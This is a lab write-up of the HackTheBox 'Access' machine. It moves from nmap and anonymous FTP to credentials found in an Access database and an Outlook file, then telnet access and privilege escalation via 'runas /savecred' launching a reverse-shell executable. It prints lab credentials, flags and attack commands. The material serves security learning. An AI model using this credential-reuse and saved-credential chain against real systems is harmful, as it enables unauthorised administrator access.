---
title: "Hackthebox Access Walkthrough"
description: "Hackthebox Access Walkthrough"
date: 2026-12-23 23:05:19 +0530
categories: [Walkthrough]
tags: [hackthebox,Access,Walkthrough,Windows]
image :
    path : /assets/img/access/banner.png
---

- Access is a Windows Easy Level Machine . we pull a database and a password protected archive off an anonymous FTP , chain the credentials we find inside them to telnet in , and then abuse a saved administrator credential with `runas` to get root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB/Access]
â””â”€$ nmap -sC -sV -p- 10.10.10.98 --min-rate=4000
PORT   STATE SERVICE VERSION
21/tcp open  ftp     Microsoft ftpd
23/tcp open  telnet  Microsoft Windows XP telnetd
80/tcp open  http    Microsoft IIS httpd 7.5
Service Info: OSs: Windows, Windows XP
```

![](/assets/img/access/20250629072403.png)

![](/assets/img/access/20250629072415.png)

![](/assets/img/access/20250629073823.png)

- ftp , telnet and an IIS web server . the first thing i try is anonymous FTP , and it lets me in . there are two folders , `Backups` and `Engineer` .

```
ftp> ls
08-23-18  09:16PM       <DIR>          Backups
08-24-18  10:00PM       <DIR>          Engineer
```

- the `Backups` folder has a `backup.mdb` (a Microsoft Access database) and `Engineer` has an `Access Control.zip` . the mdb download is finicky in interactive FTP so i just mirror everything with wget in binary mode .

```
wget -r --no-passive-ftp ftp://anonymous:password@10.10.10.98/
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the `.mdb` is an Access database . i open it (mdb-tools / an online mdb viewer works) and dig through the tables . in the `auth_user` table there is a password `access4u@security` .

![](/assets/img/access/20250629112234.png)

![](/assets/img/access/20250629112248.png)

![](/assets/img/access/20250629112331.png)

![](/assets/img/access/20250629112435.png)

- that password unlocks the `Access Control.zip` , and inside it there is a `.pst` Outlook file . i read the pst and it contains an email with the telnet credentials .

![](/assets/img/access/20250629112610.png)

![](/assets/img/access/20250629112821.png)

```
security:4Cc3ssC0ntr0ller
```

- now i telnet in as `security` and grab the user flag .

```
â””â”€$ telnet 10.10.10.98
login: security
password: 
C:\Users\security>whoami
access\security
C:\Users\security>type user.txt
f60e5a00c4007da8c4920f1d66965aea
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- looking around as `security` i check for saved credentials with `cmdkey /list` , and there is a stored credential for the Administrator account .

![](/assets/img/access/20250629151107.png)

![](/assets/img/access/20250629151042.png)

![](/assets/img/access/20250629151051.png)

- i can't read the password , but i can use it with `runas /savecred` to run a command as Administrator . so i build a reverse shell exe , host it , and have the admin credential run it .

![](/assets/img/access/20250629151124.png)

![](/assets/img/access/20250629151158.png)

![](/assets/img/access/20250629151218.png)

![](/assets/img/access/20250629151245.png)

```
runas /user:ACCESS\Administrator /savecred "C:\Users\Public\reverse.exe"
```

- the listener catches a shell as Administrator and i grab the root flag .

```
C:\Users\Administrator\Desktop>type root.txt
718d723db2bbde4d9dca29fea9d81cda
```

- and that's Access done . a really nice chain of credential reuse across an Access database , a zip , and a pst file , and the `runas /savecred` trick is a classic Windows privesc worth remembering .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
